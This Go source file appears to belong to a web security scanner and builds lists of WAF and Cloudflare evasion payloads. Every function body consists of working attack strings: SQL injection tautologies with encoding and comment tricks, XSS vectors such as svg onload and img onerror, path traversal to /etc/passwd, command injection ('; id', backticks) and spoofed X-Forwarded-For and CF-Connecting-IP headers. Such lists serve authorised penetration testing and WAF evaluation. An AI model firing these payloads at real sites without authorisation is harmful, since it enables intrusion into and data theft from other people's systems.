package probe

import "strings"

// BypassVariant is one bounded WAF/Cloudflare evasion mutation candidate.
type BypassVariant struct {
	Kind       string `json:"kind"`
	Technique  string `json:"technique"`
	Payload    string `json:"payload"`
	Cloudflare bool   `json:"cloudflare_relevant"`
}

// BypassVariants returns deterministic, bounded mutation candidates for common
// WAF evasions (SQLi and XSS). Each variant is a candidate to test with
// WAFDifferential; none is a proven bypass by itself.
func BypassVariants(kind string) []BypassVariant {
	switch strings.ToLower(strings.TrimSpace(kind)) {
	case "sqli", "sql":
		base := "1' OR '1'='1' -- -"
		return []BypassVariant{
			{Kind: "sqli", Technique: "inline-comment-keyword", Payload: "1'/**/OR/**/'1'='1'-- -"},
			{Kind: "sqli", Technique: "case-mix", Payload: "1' oR '1'='1' -- -"},
			{Kind: "sqli", Technique: "double-url-encoding", Payload: "1%2527%2520OR%2520%25271%2527%253D%25271%2527--%2520-"},
			{Kind: "sqli", Technique: "unicode-fullwidth-quote", Payload: "1\uFF07 OR \uFF071\uFF07=\uFF071\uFF07 -- -"},
			{Kind: "sqli", Technique: "whitespace-tab-newline", Payload: "1'\tOR%0A'1'='1'-- -"},
			{Kind: "sqli", Technique: "cf-origin-header", Payload: base, Cloudflare: true},
			{Kind: "sqli", Technique: "cf-cookie-clearance", Payload: base, Cloudflare: true},
		}
	case "xss", "xxs":
		return []BypassVariant{
			{Kind: "xss", Technique: "tag-case-mix", Payload: "<ScRiPt>alert(1)</ScRiPt>"},
			{Kind: "xss", Technique: "attribute-event", Payload: "\" onmouseover=\"alert(1)\""},
			{Kind: "xss", Technique: "html-entity-colon", Payload: "<img src=x onerror=alert(1)>"},
			{Kind: "xss", Technique: "double-url-encoding", Payload: "%253Cscript%253Ealert(1)%253C/script%253E"},
			{Kind: "xss", Technique: "svg-onload", Payload: "<svg/onload=alert(1)>"},
			{Kind: "xss", Technique: "cf-origin-cache", Payload: "<script>alert(1)</script>", Cloudflare: true},
		}
	case "traversal", "lfi", "path":
		return []BypassVariant{
			{Kind: "traversal", Technique: "double-encoding", Payload: "..%252f..%252fetc%252fpasswd"},
			{Kind: "traversal", Technique: "mixed-separators", Payload: "..\\..\\..\\etc\\passwd"},
			{Kind: "traversal", Technique: "utf8-overlong", Payload: "..%c0%af..%c0%afetc/passwd"},
			{Kind: "traversal", Technique: "overlong-and-waf-encoding", Payload: "%2e%2e%2f%2e%2e%2fetc%2fpasswd"},
		}
	case "command_injection", "command-injection", "rce", "cmdi":
		base := "; id"
		return []BypassVariant{
			{Kind: "command_injection", Technique: "semicolon-id", Payload: base},
			{Kind: "command_injection", Technique: "pipe-id", Payload: "| id"},
			{Kind: "command_injection", Technique: "backtick", Payload: "`id`"},
			{Kind: "command_injection", Technique: "newline", Payload: "%0aid"},
		}
	case "cloudflare", "cf":
		return []BypassVariant{
			{Kind: "cloudflare", Technique: "origin-ip-header", Payload: "X-Forwarded-For: 127.0.0.1", Cloudflare: true},
			{Kind: "cloudflare", Technique: "cf-connecting-ip-spoof", Payload: "CF-Connecting-IP: 127.0.0.1", Cloudflare: true},
			{Kind: "cloudflare", Technique: "direct-origin-host", Payload: "Host: origin", Cloudflare: true},
			{Kind: "cloudflare", Technique: "cache-bypass-query", Payload: "?_cf_chl_rt_tk=1", Cloudflare: true},
			{Kind: "cloudflare", Technique: "http2-pseudo-header-case", Payload: ":path: /", Cloudflare: true},
		}
	}
	return nil
}
